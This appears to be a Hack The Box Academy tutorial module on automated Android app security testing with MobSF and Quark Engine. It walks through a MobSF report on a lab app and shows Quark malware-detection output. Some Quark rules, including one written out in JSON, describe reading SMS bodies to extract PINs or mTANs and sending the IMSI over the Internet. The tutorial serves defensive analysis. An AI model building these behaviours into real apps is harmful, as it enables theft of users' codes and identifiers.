<!-- htb-academy-module: 281 -->

# Tools and Methodology
---

In previous modules, we focused on manually analyzing and exploiting mobile applications, using both static and dynamic techniques. While manual analysis offers flexibility and deep insight, it can be time-consuming and prone to human error. Automation flips the script, leveraging tools and frameworks to perform these tasks quickly, consistently, and with less oversight. 

Just as the Android OS has evolved and matured over time, so has the tooling. Today, there's a broad spectrum of automated tools and frameworks, supporting everything from static code review and malware detection to runtime analysis and API interaction. These modern, automated tools are the subject this module: covering their setup, execution, and how to interpret their results.

Before we dive in, let's take a moment to weigh the strengths and limitations of automated testing.

#### Pros and Cons of Automated Testing

|**Advantage**|**Description**|
|-|-|
| `Speed` | Automated tools scan code much faster than humans, rapidly finding security flaws and other bugs. |
| `Repeatability` | Tests are executed the same way every time, ensuring consistent results and making it easier to track improvements or regressions in an app's security over time. |
| `Known Vulnerabily Detection` | Automated tools typically come equipped with databases of known vulnerabilities. If any of these are present in the application, they are promply identified. |
| `Cost Efficiency` | Automating the testing process reduces the manpower and time required for security testing, which in turn lowers costs. |

|**Disadvantage**|**Description**|
|-|-|
| `Lack of Context Awareness` | Automated tools can miss issues that require human intuition or business logic understanding. |
| `Setup and Maintenance Overhead` | Setting up automated tests can be complicated and time-consuming. Also, regular updates are typically required as application features evolve and new threats emerge. |
| `Risk of Over-Reliance` | Solely relying on automated testing can be risky as it might miss complex vulnerabilities that require human insight to detect. |
| `False Positives/Negatives` | Automated tools often rely on predefined patterns and rules to spot vulnerabilities, which can lead to a higher incidence of both false positives and false negatives. This can complicate the analysis and may require additional manual verification to ensure accuracy. |

---

#### Tools for Android Penetration Testing Automation

While there are many fantastic automation tools available, we have selected a few of the most well-proven and widely-adopted tools to focus on.

|**Tool**|**Description**|
|-|-|
| [MobSF (Mobile Security Framework)](https://github.com/MobSF/Mobile-Security-Framework-MobSF/blob/master/README.md) | A comprehensive security testing framework that performs static and dynamic analysis on Android apps. Ideal for automated baseline testing. |
| [Quark Engine](https://github.com/quark-engine/quark-engine/blob/master/README.md) | Signature-based malware detection system that analyzes APK internals for suspicious behavior. |
| [Drozer](https://labs.reversec.com/tools/drozer) | A framework for exploring an application's IPC attack surface. Requires an agent be installed on the device. |
| [Objection](https://github.com/sensepost/objection/blob/master/README.md) | A Frida-based runtime exploration toolkit. Capable of injecting hooks and inspecting app behavior without requiring access to source code. |
| [Medusa](https://github.com/Ch0pin/medusa/blob/master/README.md) | A modular framework designed for automated dynamic analysis of mobile apps, with support for both Android and iOS. |

---

#### Methodology of Automated Testing

The chart below outlines a typical workflow for automated mobile testing. As you work through each section and its respective labs, take a moment to consider how each phase of the workflow maps to the challenges you're addressing, and how the tool you're using could be applied in a real-world scenario.


| **Phase** | **Description** |
| --- | --- |
| `Tool Selection` | Choose tools aligned with your target vulnerabilities, factoring in threat complexity and testing objectives. |
| `Environment Setup` | Install and configure your testing tools. Prepare the Android device (e.g., ensure root access or specific OS version) as required by the toolchain. |
| `Component Enumeration` | Gather package names, exported components (activities, services, receivers, providers), and third-party modules. |
| `Tool Configuration & Execution` | Parameterize the tools using the enumerated data, then execute them to begin the scanning or testing process. |
| `Result Analysis` | Review and interpret the findings. Discard false positives and prioritize issues based on impact and exploitability. |
| `Remediation and Re-testing` | Patch the confirmed vulnerabilities and re-test to verify the fixes, ensuring that issues are resolved effectively. |

Note that we will not explicitly cover remediation/re-testing or secure coding practices in this module. Those topics will be addressed in a separate track.


# MobSF
---

MobSF (Mobile Security Framework) is one of the most known tools for Android application penetration testing. It is an all-in-one open-source tool designed to automate the security testing of Android, iOS, and Windows mobile applications. As a web-based application, it can be installed locally or accessed through its public-facing web interface, [mobsf.live](https://mobsf.live/). With its comprehensive suite of features, MobSF conducts various aspects of security testing including (but not limited to): 

- `Static Analysis`: Examines application source code to detect insecure coding practices, privacy risks, and common vulnerabilities. This applies to both native and hybrid Android apps.

- `Dynamic Analysis`: Runs the app in a sandboxed environment to observe runtime behavior and detect vulnerabilities that manifest during execution.

- `API Testing`: Evaluates the security of web APIs used by the app, identifying issues such as insecure data transmission or unauthorized access to resources.

The intuitive MobSF web interface can be used to upload and analyze applications, producing detailed reports that highlight critical vulnerabilities along with remediation guidance. It also supports integration with other tools and CI/CD pipelines, making it well-suited for both standalone assessments and continuous security testing throughout the development lifecycle.

#### Installation

MobSF can be installed using the docker image provided in the official GitHub [repository](https://github.com/MobSF/Mobile-Security-Framework-MobSF).

```shell
docker pull opensecurity/mobile-security-framework-mobsf:v4.0.7
docker run -it --rm -p 8000:8000 opensecurity/mobile-security-framework-mobsf:v4.0.7

[INFO] 10/Nov/2026 00:15:16 - 
  __  __       _    ____  _____       _  _    ___  
 |  \/  | ___ | |__/ ___||  ___|_   _| || |  / _ \ 
 | |\/| |/ _ \| '_ \___ \| |_  \ \ / / || |_| | | |
 | |  | | (_) | |_) |__) |  _|  \ V /|__   _| |_| |
 |_|  |_|\___/|_.__/____/|_|     \_/    |_|(_)___/ 

[INFO] 10/Nov/2026 00:15:16 - Author: Ajin Abraham | opensecurity.in
[INFO] 10/Nov/2026 00:15:16 - Mobile Security Framework v4.0.7
REST API Key: f2af80d2b58df9ef0684bb27de56d9f8672354939bd6aa31796b382a5738cb94
Default Credentials: mobsf/mobsf

<SNIP>
```

Once the server is running, we can access the app's interface by navigating to the URL `http://127.0.0.1:8000` through a web browser, then login using the default credentials `mobsf/mobsf`.

![Sign-in page for MobSF with fields for username and password. Username is "mobsf." "Sign In" button below.](images/module-281-031.png)

Upon logging in, the user is provided with the following page where they can upload the APK file.

![MobSF interface with options for Scans, Dynamic Analyzer, API, and About. Central button for "Upload & Analyze" with drag-and-drop feature. Search bar for MD5. Footer links include Recent Scans and Docs.](images/module-281-030.png)

Once the APK is provided, it will be automatically analyzed, and the user will be redirected to a page that displays a detailed report with all the findings from the scans.

![MobSF dashboard showing app scores and file information for "myapp.apk" with a security score of 57/100. App information includes name, package, and SDK details. Sections for activities, services, receivers, and providers with counts and view options. Sidebar with analysis options.](images/module-281-029.png)

The `Static Analyzer` Menu on the left side provides access to several key features, including the following:

|**Feature**|**Description**|
|-|-|
| `Information` | General app information. |
| `Scan Options` | Settings for the scan. |
| `Signer Certificate` | Information about the app’s signing certificate. |
| `Permissions` | A list of permissions requested by the app. |
| `Android API` | API-related security details. |
| `Browsable Activities` | Activities accessible through web URLs. |
| `Security Analysis` | Security-specific analysis results. |
| `Malware Analysis` | Potential malware detections. |
| `Reconnaissance` | Tools for additional app data gathering. |
| `Components` | Breakdown of app components. |
| `PDF Report` | Option to generate a PDF report. |
| `Print Report` | Option to print the report. |
| `Start Dynamic Analysis` | Button to initiate dynamic analysis. |

#### Information

The `App Scores` and `File Information` section displays metrics about the application, such as the `Security Score`,rated here at 57 out of 100, and `Trackers Detection`, which shows no trackers found among 432 possibilities. A `tracker` refers to a piece of software embedded within the app that collects and transmits user data to external servers. This section also provides `File Information`, listing specifics like the file name (`myapp.apk`), file size (9MB), and various hash values (MD5, SHA1, SHA256) that verify the app's integrity. 

Moving to the `App Information`, it reveals details like the  `App Name` (`MyNoteBook`), the `Package Name` (`com.hackthebox.myapp`), and the entry point of the app (`MainActivity`). It also specifies SDK compatibility with `Target`, `Min`, and `Max SDK` levels (34 and 24), representing the range of Android versions the app is designed to work with. Lastly, the `Android Version Name` and `Code` are detailed as version 1.0 and code 1, respectively.

The next section of the `Information` tab displays the app's components. More specifically, MobSF has discovered 5 Activities, 2 Services, 2 Receivers, and 1 Provider for this app. Each component specifies whether it is exported or not. Clicking the `View` button reveals the names of the components found.

![MobSF interface displaying sections for Activities, Services, Receivers, and Providers. Lists show activities like BankActivity, services like CheckAppStateService, receivers like MyReceiver, and providers like InitializationProvider. Sidebar with analysis options.](images/module-281-028.png)

#### Scan Options

Moving on to the `Scan Options` tab, apart from the provided scanning options, there is a `Decompiled Code` section that allows you to read the `AndroidManifest.xml` file and view the app's source code in both Java-like pseudocode and Smali representations.

![MobSF interface with Scan Options and Decompiled Code sections. Scan Options include Rescan, Manage Suppressions, and Start Dynamic Analysis. Decompiled Code offers options to view AndroidManifest.xml, source, Smali, and download Java code, Smali code, and APK. Sidebar with analysis options.](images/module-281-027.png)

Clicking the `View Source` button takes us to the page shown in the following image. Here, we can navigate through the app's packages and search for files and snippets in the decompiled code.

![Java Source interface with file tree on the left, highlighting MainActivity.java. Code editor on the right shows import statements. Search options for filename and content with a clear button.](images/module-281-026.png)

The `AndroidManifest.xml` file and the Smali code representation can be accessed in the same way. These files can also be downloaded locally by clicking on the yellow download buttons located below each of the options we discussed.

1. `Decompiled Code Section`:
   - Buttons to view different parts of the app's code such as the AndroidManifest.xml, source files, and options to download Java code, Smali code, or the APK itself.
2. `Component Analysis`:
   - `Activities`: Shows the number of activities (5) and which ones are exported.
   - `Services`: Shows the number of services (2) and the exported ones.
   - `Receivers`: Lists the number of receivers (2) and those that are exported.
   - `Providers`: Details about data providers, in this case, 1 without any exported.

Each of these sections and options together form a comprehensive view of the app's structure, behavior, and security profile.

#### Signer Certificate

The `Signer Certificate` section displays key details of the app's signing certificate, which include:

- `X.509 Subject`: Identified as "CN=john doe".
- `Validity Period`: Valid from May 12, 2023, until May 5, 2048.
- `Signature Algorithm`: Uses the RSA algorithm (rsassa_pkcs1v15) with a key size of 2048 bits.
- `Issuer`: Also "CN=john doe", indicating self-signing.
- `Hashes (SHA256, SHA1, MD5, SHA512)`: Various cryptographic hashes that help verify the certificate’s authenticity.

![MobSF Signer Certificate details showing binary is signed. v2 signature is true, others false. X.509 subject is "john doe." Valid from 2023-05-12 to 2048-05-05. Hash algorithm is sha256. Includes serial number, public key algorithm, and fingerprint. Sidebar with analysis options.](images/module-281-025.png)

This is vital for assessing the application's security, as it ensures the app has not been tampered with after signing and that it is not signed using a deprecated or vulnerable signing scheme.

#### Permissions

This section indicates the permissions requested by the analyzed application, categorizing them by risk level `(normal`, `dangerous`, or `unknown`). 

![MobSF Application Permissions table listing permissions like ACCESSIBILITY_SERVICE, INTERNET, and MANAGE_EXTERNAL_STORAGE. Statuses include unknown, normal, and dangerous. Descriptions provided with "Show Files" options. Sidebar with analysis options.](images/module-281-024.png)

For example, `android.permission.INTERNET` allows full Internet access and is marked as normal, whereas permissions like `android.permission.MANAGE_EXTERNAL_STORAGE` are labeled dangerous due to their broad access to external storage (where sensitive data can be read or altered). Additionally, each permission is accompanied by a brief description, along with a provided link (`Show Files`) to the code snippets where these permissions are implemented.

![MobSF Permissions section highlighting android.permission.SYSTEM_ALERT_WINDOW marked as dangerous. Description: allows display of system-level alerts. "Show Files" reveals related Java files. Sidebar with analysis options.](images/module-281-023.png)

#### Android API

This section lists various API usages within the analyzed application.

![MobSF Android API analysis page showing a list of APIs like Base64 Decode, Crypto, and HTTP Connection, with 'Show Files' buttons for each.](images/module-281-022.png)

APIs refer to the libraries (and the specific methods within those libraries) that are accessed by the application. These can be part of the Android operating system or third-party libraries included within the app. APIs enable various functionalities such as networking, cryptography, user interface customization, data storage, multimedia management, and more. Each API category in the above image has a corresponding `Show Files` link, which lets us view the specific files where these API calls are implemented. 

Notable entries include 'HTTP Connection' and 'HTTPS Connection' for networking operations, with `HTTP` specifically categorized as insecure for server communication. We also see an entry for the `Java Reflection` API, which is often used by malicious actors to obfuscate method names when called. Clicking on the `Show Files` link on the `Java Reflection` API reveals the following calls.

![MobSF Android API section showing Java Reflection and JavaScript Interface Methods with 'Show Files' buttons and file paths listed.](images/module-281-021.png)

While most of the calls appear to originate from Android's framework or well-known third-party libraries, `com/hackthebox/myapp/BankActivity.java` seems to be a custom implementation. Let's click on it to further examine the source code.

![Code snippet showing Java imports for Android Volley and reflection, with a class declaration for BankActivity.](images/module-281-020.png)

This reveals the highlighted line `import java.lang.reflect.Method;` which indicates the use of the `Method` class. A search through the code for other instances of `Method` results in the following snippet.

![Java method doInBackground using reflection to invoke a method in MainActivity, with try-catch for handling exceptions.](images/module-281-019.png)

In the code snippet above, the method `b52a18` is invoked dynamically using Java reflection. It is retrieved from `MainActivity.class` with the specified parameter types (`String.class, String.class`). The line `declaredMethod.setAccessible(true)` bypasses visibility constraints (i.e., allowing access to methods with private or protected modifiers) even from other classes like `BankActivity`.

Using reflection to call a method is one way to conceal its functionality. While this technique can be further obfuscated by encrypting the method name, in this case, the method is referenced in plain text. A search of the code reveals the following native method declaration related to its implementation.

![Java code with native methods b52a18 and h79j31, and a static block loading library myapp.](images/module-281-018.png)

This implies that the method `b52a18` contains native code, which can be further examined manually using tools and methodologies like those shown in the previous modules.

#### Browsable Activities

The `Browsable Activities` section lists activities that can be triggered via web URLs, allowing interaction with the app directly from a browser. In this case, the app defines one browsable activity: `com.hackthebox.myapp.UpdateActivity`, which is configured to handle URLs using the custom scheme `app://myapp`.

![MobSF Browsable Activities page showing one entry: com.hackthebox.myapp.UpdateActivity with intent schemes app:// and host myapp.](images/module-281-017.png)

Browsable activities enable deep linking, letting users open specific screens or functions when the URL is accessed on a device with the app installed. While useful for integrating web and mobile experiences, this feature must be properly secured to prevent unauthorized access and ensure only intended actions are allowed.

#### Network Security

The `Network Security` subsection under `Security Analysis` reviews how the app handles network communications. In this example, two configurations are shown. The first is marked `secure`, confirming that the app blocks all cleartext (unencrypted) traffic by default, enforcing HTTPS connections. The second, flagged as `high` severity, allows unencrypted traffic to the specific domain `mynotebook.com` and the IP address `175.16.5.111`.

![MobSF Network Security page showing two entries: one secure configuration and one high-risk configuration for mynotebook.com allowing clear text traffic.](images/module-281-016.png)

This configuration is considered insecure as it permits potentially sensitive information to be transmitted unencrypted.

#### Certificate Analysis

The section `Certificate Analysis` evaluates the security aspects related to the signing certificates of the analyzed application. In this example, two entries are listed. The first, marked as a `warning`, notes that the app is signed using the `v1` signature scheme, which is vulnerable to the Janus exploit on Android 5.0–8.0. The second entry, noted as `info`, confirms that the application is signed with a code signing certificate.

![MobSF Certificate Analysis page showing two entries: one warning for Janus vulnerability due to v1 signature, and one info for code signing certificate.](images/module-281-015.png)

#### Manifest Analysis

The `Manifest Analysis` section shows various security issues detected in the app's manifest file, categorized by severity.

![MobSF Manifest Analysis page showing eight issues: one high severity for vulnerable Android version, seven warnings for network security and unprotected components.](images/module-281-014.png)

- `High`: The app can be installed on an outdated and vulnerable Android version (below 7.0) that lacks recent security updates.
- `Warning`: The app has a Network Security Configuration that could expose specific domains to security risks.
- `Warning`: Multiple components, including a Broadcast Receiver, and several Activities (such as `BankActivity`, `NoteContentActivity`, and `UpdateActivity`) are marked as `exported` without adequate protection, making them accessible to other apps on the device.
- `Warning`: The application allows data backup (`android:allowBackup=true`), potentially enabling the extraction of sensitive data through USB debugging.
- `Warning`: A Service (`CheckAppStateService`) requests the Accessibility Service permission, which can pose a significant security risks if abused. Additional manual analysis is required to ensure that this permission cannot be exploited by malicious actors.

#### Code Analysis

The `Binary Analysis` provides insights into the code found within the app's linked binary files (the included libraries).

![MobSF Binary Analysis page for libtool-checker.so showing NX bit set, full RELRO, no RPATH, and warnings for missing stack canary and fortified functions.](images/module-281-013.png)

The above example shows the analysis of a binary called `libtool-checker.so`.

- `NX Bit`: It confirms that the NX bit is set, making memory segments non-executable. This helps prevent the execution of attacker-injected shellcode.
- `Stack Canary`: It reports a significant issue, that the binary does not use stack canaries. Stack canaries prevent buffer overflow attacks by protecting the return addresses on the stack.
- `RELRO`: The binary has full RELRO (Read-Only Relocation) enabled, which secures the Global Offset Table by marking it read-only, thus preventing certain types of exploits that overwrite memory addresses.
- `Run-Time Search Path (RPATH)`: The binary does not specify a runtime search path or RPATH, which can be a security measure to ensure that the binary uses expected libraries.
- `Fortified Functions`: The binary lacks fortified functions, which are designed to prevent common vulnerabilities like buffer overflows in certain functions (e.g., `strcpy`, `gets`).
- `Symbols Availability`: This warning confirms the presence of debugging symbols. These can provide attackers with extensive details about the binary's operations, making it easier for them to analyze the code and craft targeted exploits.

#### NIAP Analysis and File Analysis

The `NIAP Analysis` section is empty, suggesting no issues related to National Information Assurance Partnership (NIAP) compliance. However, `File Analysis` highlights a concern: the app includes a hardcoded certificate file, `res/FA.der`.

![MobSF NIAP Analysis shows no entries; File Analysis lists one issue: hardcoded certificate/key file res/FA.der.](images/module-281-012.png)

Embedding sensitive files like certificates or keys directly in the app increases the risk of extraction and misuse. Best practices recommend avoiding hardcoding and using obfuscation or secure storage mechanisms.

#### APKiD

This is a subsection of the `Malware Analysis` section. Within these subsections, we are informed of any malicious activities detected in the APK. In this particular subsection, MobSF utilizes the open-source [APKiD](https://github.com/rednaga/APKiD) tool to identify and categorize compilers, packers, obfuscators, and other unusual elements within Android application packages. The analysis focuses on two DEX files: `classes.dex` and `classes2.dex`. In the `classes.dex` file, APKiD has identified `Anti-VM Code`, suggesting there is a mechanism that checks if the app is running on a virtual machine (a technique often used by malware to evade analysis).

![MobSF APKID Analysis shows two entries: classes.dex with anti-VM code and compiler details, classes2.dex with compiler details.](images/module-281-011.png)

The details mention checks against certain system properties like `Build.FINGERPRINT`, `Build.MANUFACTURER`, and `Build.TAGS`, which can be used to detect simulated environments. Additionally, the finding labeled as `Compiler` indicates the usage of the `r8` compiler without typical markers, which could raise suspicions of code obfuscation.

#### Quark Analysis

MobSF uses the open-source [Quark](https://github.com/quark-engine/quark-engine) tool to generate malware analysis reports. In this case, the analysis table appears empty, meaning no evidence of malicious behavior was found within the scanned application. This tool will be further explored in upcoming sections.

![MobSF Quark Analysis page showing no entries for potential malicious behavior.](images/module-281-010.png)

#### Abused Permissions

The `Abused Permissions` section shows any risky permissions detected in the app.

![MobSF Abused Permissions page showing top malware permissions: INTERNET, WRITE_EXTERNAL_STORAGE, READ_EXTERNAL_STORAGE, SYSTEM_ALERT_WINDOW.](images/module-281-009.png)

The `Top Malware Permissions` lists permissions that are frequently abused by known malware, such as:

- `android.permission.INTERNET` 
- `android.permission.WRITE_EXTERNAL_STORAGE`
- `android.permission.READ_EXTERNAL_STORAGE`
- `android.permission.SYSTEM_ALERT_WINDOW`. 

The `Other Common Permissions` section, although not detailed in the image, would typically list permissions that are less frequently abused, but still pose risks.

#### Server Locations

The `Server Locations` section provides a visual map of the geographical regions where the app may be communicating with external servers. In this example, the analysis identifies servers in two U.S. regions and one in China. Understanding these locations is key to analyzing data flow and evaluating compliance with data protection regulations, as well as assessing potential security risks related to cross-border data transmission.

![MobSF Server Locations page showing a world map with server locations marked in North America and Asia.](images/module-281-008.png)

The map also includes a warning about potential communication with countries under OFAC (Office of Foreign Assets Control) sanctions. Specifically, it highlights a domain with the IP address `175.16.5.111`, located in Jilin, China. This raises potential legal and security concerns regarding app usage in certain jurisdictions.

![MobSF Server Locations page showing one entry: IP 175.16.5.111 located in Jilin, China.](images/module-281-007.png)

#### Domain Malware Check

The `Domain Malware Check` section examines domains associated with the app to determine whether they are linked to known security threats.

![MobSF Domain Malware Check page showing three domains: 175.16.5.111 in Jilin, China; example.com in Ashburn, USA; mynotebook.com in Seattle, USA, all with 'ok' status.](images/module-281-006.png)

In this case, three domains are listed, each returning an `OK` status (meaning no known malware activity):

1. `175.16.5.111` – Jilin, China  
2. `example.com` – Ashburn, Virginia, USA  
3. `mynotebook.com` – Seattle, Washington, USA  

Each entry includes detailed geolocation data and links for further inspection via Google Maps.

#### URLs

This subsection of `Reconnaissance` lists all URLs used or referenced within the app's code. Several entries point to `175.16.5.111`, found in both the `libmyapp.so` native library and the `MainActivity` Java class.

![MobSF URLs page listing multiple login URLs for 175.16.5.111:8000 and files like libmyapp.so and MainActivity.java.](images/module-281-005.png)

These URLs correspond to the `/login` endpoint, suggesting they are likely used for authentication. Other entries reference domains like `example.com` and `mynotebook.com`, with paths implying additional functionality such as note uploads. This mapping of URLs to code locations is crucial for understanding how the app interacts with remote services and where data might be transmitted.

#### Firebase DB - Emails - Trackers

The `Firebase DB`, `Emails`, and `Trackers` subsections also fall under the `Reconnaissance` category.

![MobSF Reconnaissance page showing sections for Firebase Database, Emails, and Trackers with no entries listed.](images/module-281-004.png)

All three tables are empty in this case, indicating the app does not appear to use Firebase as a backend, contain hardcoded email addresses, or integrate known tracking libraries. This absence of data may suggest better privacy hygiene or a smaller attack surface in these specific areas.

#### Hardcoded Secrets - Strings

The `Hardcoded Secrets` subsection flags one potential secret, `258EAFA5-E914-47DA-95CA-C5AB0DC85B11`. Hardcoded secrets typically refer to sensitive values (API keys, cryptographic keys, or tokens) embedded directly in the app's code.

![MobSF page showing one possible hardcoded secret and sections for strings from APK resources, code, and shared objects.](images/module-281-003.png)

The `Strings` subsection catalogs readable strings extracted from the application. They are divided into three categories:  

- `APK Resources`: 6,250 strings  
- `Code`: 14,781 strings  
- `Shared Libraries`: Strings from binaries like `libmyapp.so` and `libtool-checker.so`  

These strings can include sensitive data, API endpoints, and patterns that may indicate obfuscation or malicious intent.

#### Components

The `Components` section provides an overview of key application components defined in the manifest.

![MobSF Components page listing activities, services, receivers, providers, libraries, and files, including BankActivity, CheckAppStateService, and MyReceiver.](images/module-281-002.png)

This section provides a breakdown into five categories:

1. `Activities`: It shows five activities, including `BankActivity`, `NoteContentActivity`, `NotesListActivity`, `MainActivity`, and `UpdateActivity`, which represent different screens or functions within the app.
2. `Services`: Two services are listed, `CheckAppStateService` and `MultinstanceInvalidationService`, indicating background tasks or processes that the app runs.
3. `Receivers`: Two broadcast receivers, `MyReceiver` and `ProfileInstallReceiver`, are shown, which handle communications or actions triggered by system or app events.
4. `Providers`: One provider, `InitializationProvider`, is noted, which manages shared data between different parts of the app or even different applications.
5. `Libraries`: This category is mentioned, but specifics are not visible in the results. Typically, this would list the external libraries included in the app for various functionalities.
6. `Files`: This category typically lists all files associated with the application, including configuration files, binaries, and other resources essential for its operation.

This component breakdown is useful for understanding the app's architecture and identifying any exposed or overly permissive components.

#### PDF Report - Print Report - Start Dynamic Analysis

These three options offer additional ways to interact with MobSF's output:

- `PDF Report`: Generates a comprehensive, downloadable summary of the findings—ideal for audits or sharing with stakeholders.  
- `Print Report`: Allows for direct printing of the results, useful for physical documentation. 
- `Start Dynamic Analysis`: Launches real-time testing of the app in a sandboxed environment to observe runtime behavior, such as API calls, dynamic permission requests, and actual network traffic.

#### MobSF Scorecard

The `MobSF Scorecard`, accessible from the `Information` section, summarizes the app's overall security posture.

![MobSF Application Security Scorecard for MyNoteBook 1.0: Security Score 57/100, Medium Risk, Grade B, 0 trackers, 3 high findings, 10 medium, 1 info, 4 secure, 3 hotspots. Domain config issue noted.](images/module-281-001.png)

The app receives a `Security Score` of `57/100`, followed by a `Medium Risk` rating with a `Grade B`. The `Severity Distribution` chart shows:

- 3 high-severity issues  
- 10 medium-severity issues  
- 1 informational issue  

Notably, zero user or device trackers are detected, as shown in the `Privacy Risk section`, suggesting good privacy practices. Additionally, the report categorizes these findings according to their severity levels.

---

<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b>Note:</b> For the questions below, be sure to use MobSF v4.0.7.
</div>
<br>


# Quark
---

`Quark Engine`, as stated in the official [documentation](https://quark-engine.readthedocs.io/en/latest/), is "_an open source software for automating analysis of suspicious Android application. To do so it makes use of custom Dalvik Bytecode Loader and unique scoring system that detect malicious behaviors and calculate threat level within seconds._"

#### Key Features of Quark Engine

|**Feature**|**Description**|
|-|-|
| `Malware Scoring System` | Quark Engine assigns scores to detected behaviors based on severity and impact, providing a quantifiable measure of an app’s overall threat level. |
| `Rule-Based Analysis` | The engine uses customizable JSON-based rules to detect known malicious patterns and behaviors, allowing users to update or extend detection logic. |
| `Five Levels of Crime Investigation` | Quark Analyzes APKs across five distinct layers, each focusing on different behavioral aspects of the application. |
| `Permission Analysis` | Reviews requested permissions to flag those that are excessive, suspicious, or indicative of malicious behavior. |
| `API Calls and Tracking` | Tracks API calls, especially those accessing sensitive system resources or user data, to detect suspicious activity. |
| `Dynamic Analysis` | Complements static analysis by observing app behavior at runtime, helping detect actions triggered only under specific conditions.. |
| `Graphical Reports` | Quark generates visual representations of behavior flows and interactions, simplifying the understanding of complex threat patterns. |

---

## Installation & Usage

Quark Engine can be downloaded from its Github [repository](https://github.com/quark-engine/quark-engine), or installed directly on our host machine using the following command.

```shell
python3 -m venv quark
source quark/bin/activate
pip3 install -U quark-engine
quark --version

    ________                      __
    \_____  \  __ _______ _______|  | __
     /  / \  \|  |  \__  \_  __ \  |/ /
    /   \_/.  \  |  // __ \|  | \/    <
    \_____\ \_/____/(____  /__|  |__|_ \
           \__>          \/           \/ v24.7.1
    
                An Obfuscation-Neglect Android Malware Scoring System
                
quark, version 24.7.1
```

Once the Quark Engine is installed, we will download the [Quark Rules](https://github.com/quark-engine/quark-rules) using the following commands:

```shell
git clone https://github.com/quark-engine/quark-rules
ls -l quark-rules/rules

-rw-r--r--@ 1 bertolis  bertolis  571 Jul 31 17:51 00001.json
-rw-r--r--@ 1 bertolis  bertolis  570 Jul 31 17:51 00002.json
-rw-r--r--  1 bertolis  bertolis  532 Jul 31 17:51 00003.json
-rw-r--r--  1 bertolis  bertolis  500 Jul 31 17:51 00004.json
-rw-r--r--  1 bertolis  bertolis  499 Jul 31 17:51 00005.json
```

The output above shows the directory where the JSON formatted rules reside. Now that everything is set up, we can run Quark in the terminal to scan the target APK file. The following command will provide us with an overview of the findings. The option `-s` is used to show the summary report, while the options `-a` and `-r` specify the APK file and set of rules accordingly.

```shell
quark -s -a myapp.apk -r quark-rules

<SNIP?
Requested API level 34 is larger than maximum we have, returning API level 28 instead.
100%|██████████████████████████████████████████████████████████████████████████████████████████████████████| 211/211 [00:40<00:00,  5.23it/s]
[!] WARNING: Moderate Risk
[*] Total Score: 211
+------------+---------------------------------------------------------------------------------+------------+-------+--------+
| Filename   | Rule                                                                            | Confidence | Score | Weight |
+------------+---------------------------------------------------------------------------------+------------+-------+--------+
| 00019.json | Find a method from given class name, usually for reflection                     | 100%       | 1     | 1.0    |
| 00058.json | Connect to the specific WIFI network                                            | 20%        | 1     | 0.0625 |
| 00166.json | Get SMS message body and retrieve a string from it (possibly PIN / mTAN)        | 20%        | 1     | 0.0625 |
| 00023.json | Start another application from current application                              | 40%        | 1     | 0.125  |
| 00189.json | Get the content of a SMS message                                                | 60%        | 1     | 0.25   |
| 00131.json | Get location of the current GSM and put it into JSON                            | 40%        | 1     | 0.125  |
| 00074.json | Get IMSI and the ISO country code                                               | 20%        | 1     | 0.0625 |
| 00127.json | Monitor the broadcast action events (BOOT_COMPLETED, etc)                       | 60%        | 1     | 0.25   |
| 00062.json | Query WiFi information and WiFi Mac Address                                     | 20%        | 1     | 0.0625 |
| 00170.json | Get installed applications and put the list in shared preferences               | 20%        | 1     | 0.0625 |
| 00035.json | Query the list of the installed packages                                        | 40%        | 1     | 0.125  |
| 00042.json | Query WiFi BSSID and scan results                                               | 20%        | 1     | 0.0625 |
| 00107.json | Write the IMSI number into a file                                               | 40%        | 1     | 0.125  |
| 00015.json | Put buffer stream (data) to JSON object                                         | 40%        | 1     | 0.125  |
| 00150.json | Send IMSI over Internet                                                         | 40%        | 1     | 0.125  |
<SNIP>
```

#### Summary Report

The output begins with a summary of the scan:

- **Total Score**: 211
- **Risk Level**: Moderate Risk

Quark then lists the triggered rules in a table format. Each row corresponds to a specific rule from the `quark-rules` repository, representing a particular behavior detected during analysis. The table includes the following details:


1. `Filename`: Indicates the rule file from the `quark-rules` repository that was matched. Each file defines a specific behavioral pattern relevant to malware detection.

2. `Rule`: Describes the behavior observed in the APK. These descriptions help analysts understand what potentially risky actions the application may perform.

3. `Confidence`: Reflects the engine’s certainty about the detection. Confidence levels vary across rules, with some reaching up to 100%, indicating a high level of certainty in the match.

4. `Score`: Each triggered behavior contributes a score of 1 to the app's total threat score. This helps quantify the cumulative risk posed by the application.

5. `Weight`: Represents the relative severity or impact of each behavior, ranging from 0.0625 to 0.25. Higher weights increase the overall risk score and highlight more serious threats.


#### Rules Structure

Each rule is defined using several key elements that describe the behavior it is designed to detect. 

```json
{
    "crime": "Get SMS message body and retrieve a string from it (possibly PIN / mTAN)",
    "permission": [],
    "api": [
        {
            "descriptor": "()Ljava/lang/String;",
            "class": "Landroid/telephony/SmsMessage;",
            "method": "getMessageBody"
        },
        {
            "descriptor": "(Ljava/lang/String)Ljava/util/regex/Matcher;",
            "class": "Ljava/util/regex/Pattern;",
            "method": "matcher"
        }
    ],
    "score": 1,
    "label": [
        "sms",
        "pin"
    ]
}
```

In this example, the rule includes the following components:

1. `Crime`: Describes the suspicious behavior targeted by the rule. Here, the rule detects code that accesses the body of an SMS message and extracts a string, potentially a sensitive PIN or Mobile Transaction Authentication Number (mTAN).

2. `Permission`: This rule's permission array is empty (`"permission": []`), indicating that no specific permissions are required for it to trigger. This suggests that the behavior either does not rely on runtime permissions, or that the necessary permissions are assumed to be handled elsewhere.

3. `API Calls`: The rule is triggered based on two specific API calls.

   - `Call 1`  
     - **Class**: `Landroid/telephony/SmsMessage`  
     - **Method**: `getMessageBody`  
     - **Descriptor**: `()Ljava/lang/String;`  
     This call retrieves the body of an SMS message. The descriptor shows that it takes no arguments and returns a `String`.
   - `Call 2`  
     - **Class**: `Ljava/util/regex/Pattern`  
     - **Method**: `matcher`  
     - **Descriptor**: `(Ljava/lang/String)Ljava/util/regex/Matcher;`  
     This call applies a regular expression to the SMS content to search for specific patterns, such as PINs or mTANs. The descriptor indicates it takes a `String` input and returns a `Matcher` object.

4. `Score`: Assigned a value of `1`, this score contributes to the total risk score of the APK when the rule is triggered.

5. `Label`: The rule is tagged with `["sms", "pin"]`, classifying it as related to SMS data and sensitive information such as PINs. These labels improve filtering, categorization, and reporting during analysis.

#### Total Score

The `Total Score` represents the cumulative risk assessment of the APK based on rule evaluations from the `quark-rules` repository. Each rule contributes to the final score depending on its severity and potential impact.

